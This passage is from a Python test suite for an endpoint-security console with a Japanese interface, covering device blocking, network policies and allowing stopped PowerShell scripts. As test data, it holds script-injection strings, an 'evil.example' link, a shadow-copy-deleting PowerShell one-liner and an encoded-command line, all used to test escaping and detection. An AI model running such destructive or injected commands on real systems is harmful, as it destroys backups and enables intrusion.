check(r.json()["state"] == "asking" and r.json()["every"] == 60 and [c["args"] for c in cmds] == ["state", "net"][-len(cmds):] and cmds[-1]["args"] == "net",
      "ネットワークの機器 is a question of its own, asked less often")
ncid = cmds[-1]["id"]
def dev(i, m, **kw):
    return {"i": i, "m": m, "f": NOW_S - 40 * 86400, "l": NOW_S, "r": 0, "s": 0, "b": 1, "h": 1, "p": 0, "n": "", "v": "", "k": "", "o": "", "u": "", **kw}
NET = {"now": NOW_S, "new_days": 7, "state": 1, "at": NOW_S - 70, "since": NOW_S - 40 * 86400, "learn": 0, "gw": "192.168.200.1", "devs": [
    dev("192.168.200.1", "00:11:32:aa:bb:01", v="NEC Platforms, Ltd.", k="NetworkInfrastructure", u="http://192.168.200.1/", r=1),
    dev("192.168.200.14", "f4:39:09:aa:bb:02", n="WIN-A", s=1),
    dev("192.168.200.23", "aa:bb:cc:11:22:33", n="IPCAM-23", v="Hangzhou Hikvision", k="Cameras", u="http://evil.example/", b=0, f=NOW_S - 3600),
    dev("192.168.200.23", "aa:bb:cc:11:22:33", n="twice"),
    dev("192.168.200.30", "00:11:32:aa:bb:04", n="<b>disk</b>", u="javascript:alert(1)"),
    dev("not an address", "00:11:32:aa:bb:05"), dev("192.168.200.90", "b8:27:eb:aa:bb:07", n="raspberrypi", h=0, l=NOW_S - 90000)]}
r = agent.post(f"/api/v1/commands/{ncid}/data", headers=AUTH, json={"events": [NET]})
agent.patch(f"/api/v1/commands/{ncid}", headers=AUTH, json={"state": "done", "result": "view: sent net"})
h = vlive(A, view="net").json()["html"]
check(r.status_code == 200 and "IPCAM-23" in h and "初めて見た機器 (1)" in h and "192.168.200.23" in h and "aa:bb:cc:11:22:33" in h and "twice" not in h
      and "http://192.168.200.1/" in h and "evil.example" not in h and "javascript:" not in h and "<b>disk</b>" not in h and "&lt;b&gt;disk&lt;/b&gt;" in h
      and "not an address" not in h and "いまはいない機器 (1)" in h and "<a href=\"http" not in h,
      "the devices as the PC's own page lists them; a device's page is only its own address, and never a link from the console")
# --- Block: devices a PC is not to talk with (app/netblock.py) ---
from app import netblock as nbk  # noqa: E402
from app.models import NetBlock  # noqa: E402
CAM, DISK, ROUTER, SELF = "aa:bb:cc:11:22:33", "00:11:32:aa:bb:04", "00:11:32:aa:bb:01", "f4:39:09:aa:bb:02"
def nb_beat(version="1.0.2.19"):
    return agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": version, "sensor": "kernel"})
def net_page(blocked="absent"):
    """A new answer of the PC about its network (with what it says it blocks), and the page's piece made from it."""
    age_view("net", 61)
    vlive(A, view="net")
    cid = [c for c in pending() if c["args"] == "net"][-1]["id"]
    agent.post(f"/api/v1/commands/{cid}/data", headers=AUTH, json={"events": [NET if blocked == "absent" else {**NET, "blocked": blocked}]})
    agent.patch(f"/api/v1/commands/{cid}", headers=AUTH, json={"state": "done", "result": "view: sent net"})
    return vlive(A, view="net").json()["html"]
def blocks():
    with SessionLocal() as s:
        return sorted((r.mac, r.agent_id is None) for r in s.query(NetBlock).all())
def unblocks():
    with SessionLocal() as s:
        return [c.args for c in s.query(Command).filter(Command.agent_id == agent_ui_id, Command.kind == "netblock").order_by(Command.id)]
check(nbk.clean_mac("AA:BB:CC:11:22:33") == CAM and nbk.clean_mac(" aa:bb:cc:11:22:33 ") == CAM and not nbk.clean_mac("ff:ff:ff:ff:ff:ff") and not nbk.clean_mac("01:00:5e:00:00:fb")
      and not nbk.clean_mac("00:00:00:00:00:00") and not nbk.clean_mac("aabbcc112233") and not nbk.clean_mac(None) and not nbk.clean_mac("aa:bb:cc:11:22:33:44"),
      "a hardware address is one device's: not one that stands for many, and nothing else")
r = nb_beat("1.0.2.18")
check(r.status_code == 200 and r.json()["netblock"] == "" and list(r.json())[:2] == ["ok", "netblock"], "every heartbeat's answer says which devices the PC is to block (none), before anything long")
h = net_page()
check("ブロックする" not in h and "1.0.2.19 からのパソコンでできます" in h and "/net/block" not in h, "an older sheepdog: no button, and the page says from which version")
r = post(A, PC + "/net/block", PC + "/net", mac=CAM, scope="pc")
nb_beat("1.0.2.19")
h = net_page()
check("ブロックする" not in h.replace("ブロックするようにしました", ""), "a PC that has not said what it blocks (its answer is from before the update) gets no button yet")
with SessionLocal() as s:
    s.query(NetBlock).delete()
    s.commit()
h = net_page([])
forms = re.findall(r'action="%s/net/block/ask"[^>]*><input type="hidden" name="csrf" value="[^"]+"><input type="hidden" name="mac" value="([^"]+)"' % PC, h)
check(sorted(set(forms)) == sorted([CAM, DISK, "b8:27:eb:aa:bb:07"]) and ROUTER not in forms and SELF not in forms and "ブロックしている機器" not in h,
      "「ブロックする」 at every device but the router and the PC itself")
vh = vlive(V, view="net").json()["html"]
check("/net/block" not in vh and "ブロックする" not in vh, "somebody who only looks has no button")
r = post(A, PC + "/net/block/ask", PC + "/net", mac=CAM)
check(r.status_code == 200 and "「IPCAM-23」を、ブロックしますか?" in r.text and CAM in r.text and 'name="scope" value="pc" checked' in r.text and 'name="scope" value="all"' in r.text
      and "キャンセル" in r.text and "解除できます" in r.text and blocks() == [], "the button asks first: which device, what stops, and for which PCs - nothing is done yet")
check(not [w for w in JARGON if w in shown(r.text)], "the question uses no jargon")
for bad, why in ((ROUTER, "the router"), (SELF, "the PC itself"), ("00:11:22:33:44:55", "a device the PC has not seen"), ("nonsense", "nonsense")):
    r1 = post(A, PC + "/net/block/ask", PC + "/net", mac=bad)
    r2 = post(A, PC + "/net/block", PC + "/net", mac=bad, scope="all")
    check(r1.status_code == 303 and r2.status_code == 303 and blocks() == [] and "いまは操作できません" in A.get(PC + "/net").text, f"{why} cannot be blocked")
r = post(V, PC + "/net/block", PC + "/net", mac=CAM, scope="pc")
check(r.status_code == 303 and blocks() == [] and "管理者だけ" in V.get(PC + "/net").text, "somebody who only looks cannot block")
r = A.post(PC + "/net/block", data={"csrf": "wrong", "mac": CAM, "scope": "pc"}, follow_redirects=False)
check(r.status_code == 303 and blocks() == [], "...and nothing is done without the page's own token")
r = post(B, PC + "/net/block", "/pcs", mac=CAM, scope="all")
check(blocks() == [], "another organisation cannot block on this PC")
r = post(A, PC + "/net/block", PC + "/net", mac=CAM, scope="pc")
page = A.get(PC + "/net").text
check(r.status_code == 303 and blocks() == [(CAM, False)] and "「IPCAM-23」を、" in page and "でブロックするようにしました" in page and "組織のすべてのパソコンで" not in page, "blocked for this PC: an entry, and the page says so")
check(nb_beat().json()["netblock"] == "aabbcc112233", "...and the PC is told with its next heartbeat")
with SessionLocal() as s:
    mine = s.get(Agent, agent_ui_id)
    others = s.query(Agent).filter(Agent.id != agent_ui_id).all()
    check(len(others) >= 2 and any(o.tenant_id == mine.tenant_id for o in others) and any(o.tenant_id != mine.tenant_id for o in others)
          and all(nbk.for_agent(s, o) == "" for o in others), "no other PC is told: not of this organisation, not of another")
h = net_page([])
check("ブロックしている機器 (1)" in h and "ブロックの指示を出しました" in h and "<div>このパソコンだけ</div>" in h and 'name="row" value="' in h
      and CAM not in re.findall(r'name="mac" value="([^"]+)"', h), "until the PC says it has it: an instruction that is under way, with the way back; no second button")
h = net_page([{"i": "00000000000000a1", "m": CAM, "n": "IPCAM-23", "t": NOW_S - 30, "w": 1, "x": 0, "a": ["192.168.200.23", "fe80::23"]}])
check("ブロック中" in h and "このパソコンとのあいだの通信を止めています。" in h and "担当者がブロックしました。" in h and "ブロックの指示を出しました" not in h,
      "the PC says it filters the device: the page shows it as blocked")
r = post(A, PC + "/net/block", PC + "/net", mac=CAM, scope="pc")
check(blocks() == [(CAM, False)] and "すでにブロックの一覧に入っています" in A.get(PC + "/net").text, "the same device again: nothing changes")
r = post(A, PC + "/net/block", PC + "/net", mac=CAM, scope="all")
check(blocks() == [(CAM, True)], "...for every PC of the organisation: the one entry stands for the PC's own")
with SessionLocal() as s:
    mine = s.get(Agent, agent_ui_id)
    told = {o.tenant_id == mine.tenant_id: nbk.for_agent(s, o) for o in s.query(Agent).filter(Agent.id != agent_ui_id)}
    check(told == {True: "aabbcc112233", False: ""}, "every PC of this organisation is told, and none of another")
r = post(A, PC + "/net/block", PC + "/net", mac=DISK, scope="pc")
check(nb_beat().json()["netblock"] == "001132aabb04 aabbcc112233", "two devices: the PC's own entries first, then the organisation's")
h = net_page([{"i": "00000000000000a1", "m": CAM, "n": "IPCAM-23", "t": NOW_S - 30, "w": 1, "x": 0, "a": []},
              {"i": "00000000000000a2", "m": DISK, "n": "disk", "t": NOW_S - 30, "w": 1, "x": 1, "a": []},
              {"i": "00000000000000b1", "m": "b8:27:eb:aa:bb:07", "n": "raspberrypi", "t": NOW_S - 30, "w": 0, "x": 0, "a": ["192.168.200.90"]},
              {"i": "00000000000000b2", "m": "3c:2a:f4:aa:bb:05", "n": "printer", "t": NOW_S - 30, "w": 2, "x": 0, "a": ["192.168.200.41"]},
              {"i": "00000000000000c1", "m": "00:11:22:33:44:55", "n": "<b>gone</b>", "t": NOW_S - 30, "w": 1, "x": 0, "a": ["javascript:alert(1)", "192.168.200.77"]},
              {"i": "NOT-AN-ID", "m": CAM, "w": 1}, {"i": "00000000000000d1", "m": "nonsense", "w": 1}, "x", None])
check("ブロックしている機器 (3)" in h and "つながったときから止めます" in h and "止めていません。この機器は、このパソコンがネットワークを使うために必要な機器" in h
      and "組織のすべてのパソコン</div>" in h and "すべてのパソコンで、ブロックを解除する" in h and "&lt;b&gt;gone&lt;/b&gt;" in h and "<b>gone</b>" not in h
      and "javascript:" not in h and "NOT-AN-ID" not in h and "00000000000000d1" not in h,
      "the list: away, left alone because the PC needs it, the organisation's; a name is text")
check("00000000000000b1" not in h and "00000000000000b2" not in h and "このパソコンを使う人" not in h and 'name="entry"' not in h
      and "b8:27:eb:aa:bb:07" in re.findall(r'name="mac" value="([^"]+)"', h) and h.count("ブロック中") == 0,
      "what a person of the PC blocked themselves is not shown, even if a PC sent it: the device is on the page like any other")
r = post(A, PC + "/net/unblock", PC + "/net", entry="00000000000000b1")
check(r.status_code == 303 and unblocks() == [] and blocks() == [(DISK, False), (CAM, True)] and "もう一覧にありません" in A.get(PC + "/net").text,
      "...and there is no way to take one off from here: no command goes to the PC")
with SessionLocal() as s:
    rows = {r.mac: r.id for r in s.query(NetBlock).all()}
post(B, PC + "/net/unblock", "/pcs", row=str(rows[CAM]))
post(V, PC + "/net/unblock", PC + "/net", row=str(rows[CAM]))
check(blocks() == [(DISK, False), (CAM, True)], "another organisation, or somebody who only looks, cannot take the contact's entry off")
r = post(A, PC + "/net/unblock", PC + "/net", row=str(rows[CAM]))
check(blocks() == [(DISK, False)] and nb_beat().json()["netblock"] == "001132aabb04" and "すべてのパソコンでのブロックを解除しました" in A.get(PC + "/net").text,
      "the contact takes the organisation's entry off: the next heartbeat no longer names the device")
h = vlive(A, view="net").json()["html"]
check("解除の指示を出しました。パソコンに届くと、またつながります" in h and "解除したところ" in h, "until the PC has heard: the page says the release is under way")
post(A, PC + "/net/unblock", PC + "/net", row=str(rows[DISK]))
post(A, PC + "/net/unblock", PC + "/net", row=str(rows[DISK]))
check(blocks() == [] and nb_beat().json()["netblock"] == "" and "もう一覧にありません" in A.get(PC + "/net").text, "...and the last one; taking it off twice does nothing")
h = net_page([])
check("ブロックしている機器" not in h and sorted(set(re.findall(r'name="mac" value="([^"]+)"', h))) == sorted([CAM, DISK, "b8:27:eb:aa:bb:07"]), "nothing is blocked any more: the buttons are back")
# --- When an unknown device connects: what the PCs do about devices nobody has vouched for (app/netpolicy.py) ---
from app import netpolicy as npol  # noqa: E402
from app.models import NetAllow  # noqa: E402
PI, NEWDEV = "b8:27:eb:aa:bb:07", "9a:00:00:00:00:01"
def np_beat(**kw):
    r = agent.post("/api/v1/heartbeat", headers=AUTH, json={"version": "1.0.2.30", "sensor": "kernel", "netpolicy": 1, **kw}).json()
    return r.get("netpol"), r.get("netpass")
def oks():
    with SessionLocal() as s:
        return sorted((r.mac, r.agent_id is None) for r in s.query(NetAllow).all())
def with_c(pol, blocked=(), devs=None):
    """The PC's answer of a sheepdog that knows the rules: "c" at each device, the rule, what it blocks."""
    c = {CAM: 2, DISK: 0, PI: 0, NEWDEV: 7}
    base = NET["devs"] + [dev("192.168.200.66", NEWDEV, b=0, f=NOW_S - 600)]
    return {**NET, "devs": [{**d, "c": c.get(d["m"], 0)} for d in (devs or base)], "blocked": list(blocked), "pol": pol}
def np_page(pol, blocked=()):
    global NET
    keep, NET = NET, with_c(pol, blocked)
    try:
        return net_page(list(blocked))
    finally:
        NET = keep
r = nb_beat("1.0.2.29").json()
check("netpol" not in r and "netpass" not in r, "a PC that does not say it knows the rules gets the answer it always got")
check(np_beat() == ("", ""), "at first the contact decides nothing: every PC is left to the people who use it")
NOPOL = {"m": 0, "w": 0, "r": 1, "a": []}
h = np_page(NOPOL)
check("このパソコンを使う人に任せています" in h and "自動でブロックした機器" not in h and "/net/allow" not in h and "/net/policy" in h, "the page of the network says who decides, and has the way to change it")
check("/net/policy" not in vlive(V, view="net").json()["html"], "...for somebody who may change it")
r = V.get(PC + "/net/policy", follow_redirects=False)
r2 = B.get(PC + "/net/policy", follow_redirects=False)
check(r.status_code == 303 and "知らない機器がつながったとき" not in r2.text, "the choices are for the administrators of this organisation")
h = A.get(PC + "/net/policy").text
sums = re.findall(r"この設定だと、いま [^<]+", h)
check(sums == ["この設定だと、いま 1 台がブロックされます。", "この設定だと、いま 2 台がブロックされます。", "この設定だと、いま 1 台がブロックされます。"]
      and "IPCAM-23 (192.168.200.23)" in h and "名前の分からない機器 (192.168.200.66)" in h and re.search(r'name="rule" value="" checked', h) and "おすすめ" in h,
      f"before choosing: how many devices each choice would block now, and which {sums}")
check(not [w for w in JARGON if w in shown(h)], "the choices use no jargon")
r = A.post(PC + "/net/policy", data={"csrf": "wrong", "rule": "2"}, follow_redirects=False)
post(V, PC + "/net/policy", PC + "/net", rule="2")
post(B, PC + "/net/policy", "/pcs", rule="2")
post(A, PC + "/net/policy", PC + "/net", rule="7")
check(np_beat() == ("", ""), "nobody else can choose, and nothing but the four")
# the organisation's setting
h = A.get("/settings?s=net").text
check("知らない機器がつながったとき" in h and "この設定だと、いま 1 台がブロックされます。" in h and "パソコンごとに任せる" in h and re.search(r'name="release" value="1" checked', h) and "まだありません。" in h,
      "設定 → ネットワークの機器: the four choices with what they would block, and who can unblock")
check(not [w for w in JARGON if w in shown(h)], "...without jargon")
vh = V.get("/settings?s=net").text
check("<fieldset" in vh and "disabled" in vh and 'action="/settings/net"' in vh and "いまの一覧を集める" not in vh, "somebody who only looks sees it and cannot change it")
post(V, "/settings/net", "/settings?s=net", rule="1", release="1")
post(A, "/settings/net", "/settings?s=net", rule="9", release="1")
A.post("/settings/net", data={"csrf": "wrong", "rule": "1", "release": "1"}, follow_redirects=False)
check(np_beat() == ("", ""), "...nor does anything else change it")
r = post(A, "/settings/net", "/settings?s=net", rule="1", release="1")
check(r.status_code == 303 and np_beat() == ("1r", "") and "保存しました" in A.get("/settings?s=net").text, "the organisation's rule reaches the PC with its next heartbeat, and says the person may unblock")
with SessionLocal() as s:
    mine = s.get(Agent, agent_ui_id)
    for o in s.query(Agent).filter(Agent.id != agent_ui_id):
        got = npol.for_agent(s, o, s.get(Tenant, o.tenant_id))
        assert got == {"netpol": "1r" if o.tenant_id == mine.tenant_id else "", "netpass": ""}, got
check(True, "...and every PC of this organisation, none of another")
post(A, "/settings/net", "/settings?s=net", rule="1")
check(np_beat() == ("1-", ""), "without the tick, only the contact unblocks")
post(A, PC + "/net/policy", PC + "/net", rule="own")
check(np_beat() == ("", ""), "one PC left to its people, apart from the others")
check("別の設定にしているパソコン" in A.get("/settings?s=net").text, "...which the settings list")
post(A, PC + "/net/policy", PC + "/net", rule="2")
check(np_beat() == ("2-", ""), "...or with a rule of its own")
post(A, PC + "/net/policy", PC + "/net", rule="")
post(A, "/settings/net", "/settings?s=net", rule="1", release="1")
check(np_beat() == ("1r", ""), "back to the organisation's")
# what it blocked, and letting a device through
AUTO = {"i": "00000000000000e1", "m": NEWDEV, "n": "", "t": NOW_S - 30, "w": 3, "x": 0, "a": ["192.168.200.66"]}
h = np_page(NOPOL)
check("保存しました。パソコンに届くまで" in h, "until the PC says it holds the rule: on its way")
ORG = {"m": 1, "w": 1, "r": 1, "a": [{"m": PI, "n": "<b>pi</b>", "w": 0}]}
h = np_page(ORG, [AUTO])
check("自動でブロックした機器 (1)" in h and "知らない機器の設定で、自動でブロックしました。" in h and "組織の設定" in h and "パソコンを使う人も解除できます" in h
      and "このパソコンを使う人が解除" in h and "<b>pi</b>" not in h and "ブロックしている機器" not in h,
      "what the rule blocked is shown apart from what a person blocked; what the person at the PC let through is said")
check(NEWDEV in re.findall(r'action="%s/net/allow"[^>]*><input type="hidden" name="csrf" value="[^"]+"><input type="hidden" name="mac" value="([^"]+)"' % PC, h), "...with the way to unblock")
check("/net/allow" not in vlive(V, view="net").json()["html"], "...not for somebody who only looks")
for who, back in ((V, PC + "/net"), (B, "/pcs")):
    post(who, PC + "/net/allow", back, mac=NEWDEV, scope="all")
for bad in (ROUTER, SELF, "00:11:22:33:44:55", "x"):
    post(A, PC + "/net/allow", PC + "/net", mac=bad, scope="all")
A.post(PC + "/net/allow", data={"csrf": "wrong", "mac": NEWDEV, "scope": "pc"}, follow_redirects=False)
check(oks() == [], "nobody else can allow a device, and only one this PC has seen can be")
post(A, PC + "/net/allow", PC + "/net", mac=NEWDEV, scope="pc")
check(oks() == [(NEWDEV, False)] and np_beat() == ("1r", "9a0000000001") and "許可しました" in A.get(PC + "/net").text, "unblocked on this PC: the PC is told with the next heartbeat")
h = vlive(A, view="net").json()["html"]
check("自動でブロックした機器" not in h and "許可済み" in h and "許可した機器 (2)" in h, "...and the page has it among the allowed ones")
check("この設定だと、いまブロックされる機器はありません。" in A.get(PC + "/net/policy").text, "an allowed device is not counted any more")
post(A, PC + "/net/allow", PC + "/net", mac=NEWDEV, scope="pc")
check("すでに許可しています" in A.get(PC + "/net").text and oks() == [(NEWDEV, False)], "twice: nothing changes")
post(A, PC + "/net/allow", PC + "/net", mac=NEWDEV, scope="all")
check(oks() == [(NEWDEV, True)], "on every PC: the one entry stands for the PC's own")
with SessionLocal() as s:
    rid = s.query(NetAllow).one().id
post(B, "/settings/net/unallow", "/settings?s=net", row=str(rid))
post(V, "/settings/net/unallow", "/settings?s=net", row=str(rid))
post(B, PC + "/net/unallow", "/pcs", row=str(rid))
check(oks() == [(NEWDEV, True)] and NEWDEV in A.get("/settings?s=net").text, "the list is in the settings; another organisation cannot take one off")
post(A, "/settings/net/unallow", "/settings?s=net", row=str(rid))
check(oks() == [] and np_beat() == ("1r", ""), "...the contact can")
# a device blocked by hand, and unblocked while the rule is on
post(A, PC + "/net/allow", PC + "/net", mac=CAM, scope="pc")
post(A, PC + "/net/block", PC + "/net", mac=CAM, scope="pc")
check(oks() == [] and blocks() == [(CAM, False)], "a device blocked by hand is no longer an allowed one")
with SessionLocal() as s:
    rid = s.query(NetBlock).one().id
post(A, PC + "/net/unblock", PC + "/net", row=str(rid))
check(blocks() == [] and oks() == [(CAM, False)], "...and unblocking it lets it through for good, whatever the rule")
with SessionLocal() as s:
    rid = s.query(NetAllow).one().id
post(A, PC + "/net/unallow", PC + "/net", row=str(rid))
check(oks() == [], "taken off on the PC's page as well")
# room: as many as a PC keeps
with SessionLocal() as s:
    t, u = s.get(Agent, agent_ui_id).tenant_id, s.query(User).filter(User.role == "owner").first().id
    s.add_all([NetAllow(tenant_id=t, agent_id=agent_ui_id, mac=f"9a:00:00:00:01:{i:02x}", name="x", created_by=u) for i in range(npol.PER_PC)])
    s.commit()
post(A, PC + "/net/allow", PC + "/net", mac=NEWDEV, scope="all")
check(len(oks()) == npol.PER_PC and "これ以上は許可できません" in A.get(PC + "/net").text and len(np_beat()[1]) == npol.PER_PC * 13 - 1, "no more than a PC can hold: said, not dropped later")
with SessionLocal() as s:
    s.query(NetAllow).delete()
    s.commit()
# the notice of a device that was stopped at once
for blocked in ("", "yes"):
    agent.post("/api/v1/alerts", headers=AUTH, json={"alerts": [alert("net_new_device", "Device seen on the network for the first time", "medium", category="network_device",
               State="new", IpAddress="192.168.200.66", MacAddress=NEWDEV, Vendor="", DeviceName="", **({"Blocked": blocked} if blocked else {}))]})
    with SessionLocal() as s:
        aid = s.query(Alert).filter(Alert.agent_id == agent_ui_id, Alert.rule_id == "net_new_device").order_by(Alert.id.desc()).first().id
    check(("この機器を自動でブロックしました" in A.get(f"/alerts/{aid}").text) == bool(blocked), "the お知らせ of a new device says whether it was blocked at once")
# getting the lists the numbers come from
age_view("net", 61)
r = post(A, "/settings/net/ask", "/settings?s=net")
asked_net = [c["id"] for c in pending() if c["args"] == "net"]
check(len(asked_net) == 1 and "一覧を頼みました" in A.get("/settings?s=net").text, "「いまの一覧を集める」 asks the PCs that are on, once each")
post(V, "/settings/net/ask", "/settings?s=net")
post(A, "/settings/net/ask", "/settings?s=net")
check([c for c in pending() if c["args"] == "net"] == [], "...and not again while the question is on its way")
agent.post(f"/api/v1/commands/{asked_net[0]}/data", headers=AUTH, json={"events": [with_c(NOPOL)]})
agent.patch(f"/api/v1/commands/{asked_net[0]}", headers=AUTH, json={"state": "done", "result": "view: sent net"})
got = pv.clean_net([with_c({"m": 9, "w": "x", "r": 5, "a": [{"m": "x"}, None, {"m": CAM, "n": "a\x00b", "w": 7}, {"m": CAM}]}, [AUTO, {**AUTO, "w": 0, "i": "00000000000000e2"}])])
check(got["pol"] == {"m": 0, "w": 0, "r": 0, "a": [{"m": CAM, "n": "a b", "w": 0}]} and [x["m"] for x in got["auto"]] == [NEWDEV] and got["blocked"] == [], "what a PC says of its rule is cleaned")
post(A, "/settings/net", "/settings?s=net", rule="", release="1")
check(np_beat() == ("", ""), "left to the PCs again")
nb_beat("1.0.2.19")
h = net_page([])
got = pv.clean_net([{**NET, "blocked": "x"}])
check(got["blocked"] is None and pv.clean_net([NET])["blocked"] is None
      and pv.clean_net([{**NET, "blocked": [{"i": "00000000000000a1", "m": CAM, "w": 1, "a": "x"}, {"i": "00000000000000a2", "m": DISK, "w": 0}, {"i": "00000000000000a3", "m": DISK, "w": 2},
                                            {"i": "00000000000000a4", "m": DISK}, {"i": "00000000000000a5", "m": DISK, "w": "1"}]}])["blocked"]
      == [{"i": "00000000000000a1", "m": CAM, "n": "", "t": 0, "x": False, "a": []}],
      "what a PC says it blocks is read strictly: no list is no list, an entry has only what an entry has, and only the contact's entries are kept")
for c in pending():
    agent.patch(f"/api/v1/commands/{c['id']}", headers=AUTH, json={"state": "done", "result": "view: sent state"})
steps = A.get(PC + "/settings").text
check("view" not in shown(steps) and "専門家向けの操作" in steps, "the list of steps on the PC's page is not filled with the pages' own questions")
db_set(Agent, (Agent.id == agent_ui_id,), version=version_before)

# --- Treat as no problem from now on: the same thing by the same program is not put before a person again (app/quiet.py) ---
from app import quiet as qt  # noqa: E402
# --- a PowerShell script stopped before it ran: what is said, and 「このスクリプトは止めない」 (app/gateallow.py) ---
from app import gateallow  # noqa: E402
from app.models import GateAllow  # noqa: E402
ratelimit._buckets.clear()
SHA = "ab" * 32
def stopped_script(act=3, sha=SHA, n=1, rule="ps_script_shadow_delete", **more):
    f = {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ProcessId": "4242", "ScriptPath": "C:\\仕事\\backup.ps1",
         "ScriptHash": sha, "ScriptBlockText": " gwmi win32_shadowcopy | % { $_.delete() } <b>", "ParentImage": "C:\\Windows\\explorer.exe", **more}
    return {"time": f"2026-07-07T05:00:00.{n:03d}Z", "host": "WIN-A", "rule_id": rule, "title": "PowerShell script deletes shadow copies",
            "level": "high", "category": "ps_script", "act": act, "fields": {k: v for k, v in f.items() if v}}
def last_id():
    with SessionLocal() as s:
        return s.query(Alert).order_by(Alert.id.desc()).first().id
def n_allow():
    with SessionLocal() as s:
        return s.query(GateAllow).count()
def list_of(auth=AUTH):
    r = agent.post("/api/v1/heartbeat", headers=auth, json={**HB, "gate": 1})
    return r.json()["gate_allow"]
ingest(key, stopped_script())
ga_id = last_id()
with SessionLocal() as s:
    check(s.get(Alert, ga_id).act == 3, "what the PC did about a script is kept")
page = A.get(f"/alerts/{ga_id}").text
check("スクリプトを動く前に止め、動かそうとしたアプリも閉じました。" in page and "動く前に" in page and "ブロック" in page and "このスクリプトは止めない" in page
      and f'href="/alerts/{ga_id}/allow"' in page and f'action="/alerts/{ga_id}/allow"' not in page and not [w for w in JARGON if w in visible(page.split("<details")[0])],
      "the notice says so, and leads to a page before the script is let run: it has no button for it")
check(f'href="/alerts/{ga_id}/allow"' not in V.get(f"/alerts/{ga_id}").text and "管理者だけ" in V.get(f"/alerts/{ga_id}/allow").text
      and post(V, f"/alerts/{ga_id}/allow", f"/alerts/{ga_id}").status_code == 303 and "見つかりません" in B.get(f"/alerts/{ga_id}/allow").text
      and post(B, f"/alerts/{ga_id}/allow", "/alerts").status_code == 303
      and TestClient(app).post(f"/alerts/{ga_id}/allow", data={}, follow_redirects=False).headers["location"] == "/login"
      and A.post(f"/alerts/{ga_id}/allow", data={"csrf": "nope"}, follow_redirects=False).status_code == 303 and n_allow() == 0,
      "only an administrator of that organization can, and not without the page's token")
conf = A.get(f"/alerts/{ga_id}/allow").text
check("これから止めないようにしますか" in conf and "win32_shadowcopy" in conf and "&lt;b&gt;" in conf and "C:\\仕事\\backup.ps1" in conf and "explorer.exe" in conf and "言われたものは" in conf
      and 'name="scope" value="pc" checked' in conf and not [w for w in JARGON if w in visible(conf)], "the step before: what it was stopped for, from where, and a word about being talked into it")
r = post(A, f"/alerts/{ga_id}/allow", f"/alerts/{ga_id}/allow", scope="pc", note="会計\nソフト")
with SessionLocal() as s:
    g = s.query(GateAllow).one()
    check(r.status_code == 303 and (g.agent_id, g.tenant_id, g.sha256, g.rule_id, g.path, g.note) == (agent_ui_id, a_tid, SHA, "ps_script_shadow_delete", "C:\\仕事\\backup.ps1", "会計ソフト"), "made, for that PC")
check(list_of() == SHA and list_of(AUTH_B) == "", "the PC hears of it with its next answer, another organization's does not")
page = A.get(f"/alerts/{ga_id}").text
check("このスクリプトは止めません" in page and f"/allow/{g.id}/revoke" in page and f'href="/alerts/{ga_id}/allow"' not in page, "the notice says that it is let run")
r = post(A, f"/alerts/{ga_id}/allow", f"/alerts/{ga_id}", scope="all")
check(n_allow() == 1, "the same one is not made twice")
page = A.get("/alerts?show=quiet").text
check("止めないスクリプト" in page and "backup.ps1" in page and "会計ソフト" in page and "止めないスクリプト" not in B.get("/alerts?show=quiet").text, "the list has it, for that organization")
post(B, f"/allow/{g.id}/revoke", "/alerts?show=quiet"); post(V, f"/allow/{g.id}/revoke", "/alerts?show=quiet")
check(n_allow() == 1, "nobody else takes it back")
r = post(A, f"/allow/{g.id}/revoke", "/alerts?show=quiet")
check(r.status_code == 303 and n_allow() == 0 and list_of() == "", "taken back: the PC's list is empty again")
post(A, f"/alerts/{ga_id}/allow", f"/alerts/{ga_id}/allow", scope="all")
with SessionLocal() as s:
    check(s.query(GateAllow).one().agent_id is None and list_of() == SHA, "...or for all PCs")
    s.query(GateAllow).delete()
    s.commit()
for i, (why, al) in enumerate((("too long", stopped_script(sha="", n=2, ScriptCut="yes")), ("not a fingerprint", stopped_script(sha="AB" * 32, n=3)), ("only recorded", stopped_script(act=0, n=4)),
                               ("another rule", stopped_script(rule="office_child_script", n=5)))):
    ingest(key, al)
    x = last_id()
    post(A, f"/alerts/{x}/allow", f"/alerts/{x}", scope="all")
    check(n_allow() == 0 and f'href="/alerts/{x}/allow"' not in A.get(f"/alerts/{x}").text, f"no script to let run: {why}")
ingest(key, stopped_script(act=7, n=6), stopped_script(act=4, n=7, sha="cd" * 32, ScriptPath=""))
with SessionLocal() as s:
    two = s.query(Alert).order_by(Alert.id.desc()).limit(2).all()
    two.reverse()
    check([a.act for a in two] == [0, 4], "what is no word of ours is not kept")
    from app.plain import stopped as _stopped
    check(not _stopped(two[1]) and _stopped(s.get(Alert, ga_id)), "where the program goes on, it counts as not stopped: a dangerous one waits for a person")
    from app import attention as _att
    st = _att.steps(s, a_tid, [s.get(Alert, ga_id), two[1]])
    check([(x["head"], x["sub"], x["st"]) for k in (ga_id, two[1].id) for x in st[k]["steps"][1:2]] == [("ブロック", "動く前に", "blk"), ("ブロック", "スクリプトだけ", "blk")], "its step says when")
    page = A.get(f"/alerts/{ga_id}").text
    check("動かそうとしたアプリは開いたままです" in page, "...and the notice, that the program is still open")
    check(page.count("/allow\"") == 2 and f'href="/alerts/{ga_id}/allow"' in page and f'href="/alerts/{two[1].id}/allow"' in page and "ファイルのないスクリプト" in page and "長くて全部を" in page,
          "a notice with several scripts in it: each of them once, and which cannot be let run")
    for a in s.query(Alert).filter(Alert.ts.like("2026-07-07T05:00:00%")):
        s.delete(a)
    s.commit()

from app.models import Quiet  # noqa: E402
ratelimit._buckets.clear()
_qtick = iter(range(1, 1000))
PWSH = "\\??\\C:\\Program Files\\PowerShell\\7\\pwsh.exe"
CLAUDE1 = "C:\\Users\\suzuki\\AppData\\Roaming\\Claude\\claude-code\\2.1.300\\claude.exe"
CLAUDE2 = "C:\\Program Files\\WindowsApps\\Claude_2.1.353\\app\\Claude.exe"
def qalert(level="medium", rule="ps_encoded", **fields):
    return {"time": f"2026-07-07T06:00:00.{next(_qtick):03d}Z", "host": "WIN-A", "rule_id": rule, "title": "PowerShell encoded command",
            "level": level, "category": "process_creation", "event_id": 1, "fields": fields}
def by_claude(parent=CLAUDE1, signer="Microsoft Corporation", psigner="Anthropic, PBC", **more):
    f = {"Image": PWSH, "CommandLine": "pwsh -EncodedCommand SQBFAFgA", "ProcessId": "4242", "ParentProcessId": "6328", **more}
    if parent:
        f["ParentImage"] = parent
    if signer:
